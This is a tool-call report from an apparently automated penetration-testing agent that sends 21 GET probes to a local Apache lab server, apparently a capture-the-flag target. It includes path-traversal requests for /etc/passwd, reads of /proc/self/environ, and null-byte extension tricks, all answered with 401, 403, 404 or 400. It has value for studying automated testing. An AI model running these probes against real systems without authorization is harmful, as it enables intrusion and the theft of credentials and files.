# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6
- **Identifier**: batch_proc_cgi_userdir_php_vec
- **Call ID**: 3IwzEPScvvBj0tdSgRAIYnE4s6G

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32829
concurrent: 10
delay-seconds: 0
https: auto
max-body-size: 200
method: GET
paths: |-
    /proc/self/fd/1
    /proc/self/environ
    /proc/self/cmdline
    /proc/version
    /proc/net/fib_trie
    /cgi-bin/
    /cgi-bin/printenv
    /cgi-bin/test
    /~root/
    /~www-data/
    /~flag/
    /~admin/
    /icons/.php
    /icons/index.php
    /icons/README%00.php
    /icons/.php%00.jpg
    /icons/info.php
    /server-status?auto
    /server-info
    /..%2fvar/www/
    /%2e%2e/etc/passwd
redirect-times: 3
timeout: 5
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 21
[info] Concurrency: 10, Delay: 0.00s, Timeout: 5s
[info] Starting concurrent batch requests...
[info] [10/21] /~www-data/ -> Status: 401, Size: 459 bytes
[info] [1/21] /proc/self/fd/1 -> Status: 401, Size: 459 bytes
[info] [9/21] /~root/ -> Status: 401, Size: 459 bytes
[info] [5/21] /proc/net/fib_trie -> Status: 401, Size: 459 bytes
[info] [8/21] /cgi-bin/test -> Status: 401, Size: 459 bytes
[info] [4/21] /proc/version -> Status: 401, Size: 459 bytes
[info] [7/21] /cgi-bin/printenv -> Status: 401, Size: 459 bytes
[info] [6/21] /cgi-bin/ -> Status: 401, Size: 459 bytes
[info] [2/21] /proc/self/environ -> Status: 401, Size: 459 bytes
[info] [3/21] /proc/self/cmdline -> Status: 401, Size: 459 bytes
[info] [11/21] /~flag/ -> Status: 401, Size: 459 bytes
[info] [19/21] /server-info -> Status: 401, Size: 459 bytes
[info] [12/21] /~admin/ -> Status: 401, Size: 459 bytes
[info] [13/21] /icons/.php -> Status: 404, Size: 286 bytes
[info] [14/21] /icons/index.php -> Status: 404, Size: 291 bytes
[info] [15/21] /icons/README%00.php -> Status: 404, Size: 288 bytes
[info] [16/21] /icons/.php%00.jpg -> Status: 404, Size: 286 bytes
[info] [17/21] /icons/info.php -> Status: 404, Size: 290 bytes
[info] [18/21] /server-status?auto -> Status: 403, Size: 300 bytes
[info] [20/21] /..%2fvar/www/ -> Status: 404, Size: 287 bytes
[info] [21/21] /%2e%2e/etc/passwd -> Status: 400, Size: 304 bytes
[info] === Batch Request Summary ===
[info] Total: 21, Success: 21, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1093347561.txt
[info] === Batch HTTP Request Results ===
Total Requests: 21
Successful: 21
Filtered: 0
Errors: 0

--- Request #10 ---
Path: /~www-data/
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #1 ---
Path: /proc/self/fd/1
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #9 ---
Path: /~root/
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #5 ---
Path: /proc/net/fib_trie
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #8 ---
Path: /cgi-bin/test
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #4 ---
Path: /proc/version
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #7 ---
Path: /cgi-bin/printenv
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #6 ---
Path: /cgi-bin/
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #2 ---
Path: /proc/self/environ
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #3 ---
Path: /proc/self/cmdline
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #11 ---
Path: /~flag/
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #19 ---
Path: /server-info
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #12 ---
Path: /~admin/
Status: 401
Size: 459 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 401 Unauthorized
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
WWW-Authenticate: Basic realm="Protected Area"
Content-Type: text/html; charset=iso-8859-1
Content-Len
... (truncated)

--- Request #13 ---
Path: /icons/.php
Status: 404
Size: 286 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 286

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #14 ---
Path: /icons/index.php
Status: 404
Size: 291 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 291

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #15 ---
Path: /icons/README%00.php
Status: 404
Size: 288 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 288

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #16 ---
Path: /icons/.php%00.jpg
Status: 404
Size: 286 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 286

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #17 ---
Path: /icons/info.php
Status: 404
Size: 290 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #18 ---
Path: /server-status?auto
Status: 403
Size: 300 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 403 Forbidden
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 300

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #20 ---
Path: /..%2fvar/www/
Status: 404
Size: 287 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 287

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTM
... (truncated)

--- Request #21 ---
Path: /%2e%2e/etc/passwd
Status: 400
Size: 304 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 400 Bad Request
Date: Fri, 04 Dec 2026 10:25:06 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 304

<!DOCTYPE HTML PUB
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 10     /~www-data/                                        401      459       
[info] 1      /proc/self/fd/1                                    401      459       
[info] 9      /~root/                                            401      459       
[info] 5      /proc/net/fib_trie                                 401      459       
[info] 8      /cgi-bin/test                                      401      459       
[info] 4      /proc/version                                      401      459       
[info] 7      /cgi-bin/printenv                                  401      459       
[info] 6      /cgi-bin/                                          401      459       
[info] 2      /proc/self/environ                                 401      459       
[info] 3      /proc/self/cmdline                                 401      459       
[info] 11     /~flag/                                            401      459       
[info] 19     /server-info                                       401      459       
[info] 12     /~admin/                                           401      459       
[info] 13     /icons/.php                                        404      286       
[info] 14     /icons/index.php                                   404      291       
[info] 15     /icons/README%00.php                               404      288       
[info] 16     /icons/.php%00.jpg                                 404      286       
[info] 17     /icons/info.php                                    404      290       
[info] 18     /server-status?auto                                403      300       
[info] 20     /..%2fvar/www/                                     404      287       
[info] 21     /%2e%2e/etc/passwd                                 400      304       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
